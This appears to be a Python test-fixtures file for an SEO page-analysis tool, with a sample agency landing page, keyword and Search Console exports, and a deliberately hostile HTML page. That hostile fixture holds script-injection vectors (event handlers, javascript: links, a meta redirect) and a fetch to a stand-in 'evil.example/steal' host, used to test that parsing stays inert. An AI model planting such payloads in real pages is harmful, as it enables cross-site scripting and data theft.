"""Test fixtures for v2: realistic and hostile HTML pages, keyword-tool and Search Console exports."""

REALISTIC_HTML = """<!doctype html>
<html lang="en"><head>
<meta charset="utf-8">
<title>Meta Ads Agency in Los Angeles | Monetize Brands</title>
<meta name="Description" content="Meta ads agency in Los Angeles for service businesses. One in-house team runs creative, targeting and follow-up. Book a free strategy call.">
<meta name="robots" content="noindex, follow">
<meta property="og:url" content="https://monetizebrands.com/service-meta-ads">
<link rel="canonical" href="https://monetizebrands.com/service-meta-ads/">
<script type="application/ld+json">{"@context":"https://schema.org","@graph":[{"@type":"ProfessionalService","name":"Monetize Brands","address":{"@type":"PostalAddress","streetAddress":"417 Arden Ave"}},{"@type":"BreadcrumbList","itemListElement":[]},{"@type":["WebPage","FAQPage"]}]}</script>
<script type="application/ld+json">{ this is not json </script>
<style>.hero{color:red}</style>
</head>
<body>
<header><nav><a href="/">Home</a> <a href="/services">Services</a> <a href="https://monetizebrands.com/about">About</a></nav></header>
<main>
<h1>Facebook and Instagram are a creative auction.</h1>
<p>Monetize Brands runs Meta ads for service businesses across Los Angeles and the San Fernando Valley. Creative changes in days because the content team is in-house.</p>
<h2>How Meta ads work for service businesses</h2>
<p>Every ad competes in an auction. The ads that win are the ones people stop for, so creative matters more than settings.</p>
<ul><li>Short-form video shot in-house</li><li>Lead forms routed to the CRM</li></ul>
<h3>What happens on the first call</h3>
<p>Stepan reviews your numbers in a free 30-minute strategy call. <a href="https://monetizebrands.com/contact">Book a call</a> or read <a href="https://other-site.com/post">an outside article</a>.</p>
<img src="https://monetizebrands.com/team.webp" alt="Meta ads team reviewing creative">
<img src="https://monetizebrands.com/chart.webp">
<script>window.__inlineScriptRan = true;</script>
</main>
<aside>Sidebar promo: subscribe to the newsletter</aside>
<footer><a href="/privacy">Privacy</a> Footer text 417 Arden Ave</footer>
</body></html>"""

HOSTILE_HTML = """<html><head><title>Hostile &lt;page&gt;</title>
<script>window.__pwned1 = 1; fetch('https://evil.example/steal');</script>
<meta http-equiv="refresh" content="0;url=https://evil.example/">
<link rel="stylesheet" href="https://evil.example/x.css">
</head><body onload="window.__pwned6=1">
<main>
<h1 onclick="window.__pwned2=1">Hello <b>there</b> &lt;script&gt;</h1>
<img src="https://evil.example/x.png" onerror="window.__pwned3=1">
<p>Text with <script>window.__pwned4=1</script> a script and a <a href="javascript:window.__pwned5=1">javascript link</a>.</p>
<p>Literal markup as text: &lt;img src=x onerror=alert(1)&gt;</p>
<iframe src="javascript:parent.__pwned7=1"></iframe>
<svg onload="window.__pwned8=1"><script>window.__pwned9=1</script></svg>
<h2><img src=x onerror="window.__pwned10=1">Heading with an image</h2>
</main></body></html>"""

KP_TSV = "Keyword Stats 2026-12-01 at 10_14_52\nAll locations\nKeyword\tCurrency\tAvg. monthly searches\tThree month change\tYoY change\tCompetition\tCompetition (indexed value)\tTop of page bid (low range)\tTop of page bid (high range)\nmeta ads agency los angeles\tUSD\t140\t0%\t0%\tMedium\t45\t4.12\t15.33\nseo agency glendale\tUSD\t90\t-10%\t0%\tLow\t20\t3.00\t9.80\nnew keyword from planner\tUSD\t1,300\t0%\t0%\tHigh\t81\t5.10\t22.40\n"

GSC_PAGES = "Top pages,Clicks,Impressions,CTR,Position\nhttps://monetizebrands.com/,120,4000,3%,4.2\nhttps://monetizebrands.com/service-meta-ads,14,900,1.56%,8.4\nhttps://monetizebrands.com/services/meta-ads-agency-los-angeles,2,640,0.31%,3.1\nhttps://www.monetizebrands.com/about/,0,15,0%,22\nhttps://some-other-site.com/page,5,50,10%,3\n"

GSC_PAGES_OLD = "Top pages,Clicks,Impressions,CTR,Position\nhttps://monetizebrands.com/,100,3500,2.86%,4.8\nhttps://monetizebrands.com/service-meta-ads,9,700,1.29%,11.2\n"

GSC_QUERIES = "Top queries,Clicks,Impressions,CTR,Position\nmeta ads agency los angeles,6,410,1.46%,9.3\nseo agency glendale,1,120,0.83%,14.1\nmonetize brands,90,300,30%,1\n"

QUERY_PAGE_CSV = "Query,Page,Clicks,Impressions,Position\nmeta ads agency los angeles,https://monetizebrands.com/service-meta-ads,4,300,9\nmeta ads agency los angeles,https://monetizebrands.com/services/meta-ads-agency-los-angeles,2,110,12\nseo agency glendale,https://monetizebrands.com/service-seo,1,120,14\n"

AHREFS_CSV = '"#","Keyword","Volume","KD","CPC","Traffic","Current position","Current URL"\n1,"meta ads agency, los angeles","1,200",23,2.5,40,7,"https://monetizebrands.com/service-meta-ads"\n2,"facebook ads ""expert"" glendale",150,12,3.1,5,15,https://monetizebrands.com/service-meta-ads\n3,"seo agency glendale",90,41,4,0,,\n'


def utf16le_bom(text):
    return list(b"\xff\xfe" + text.encode("utf-16-le"))
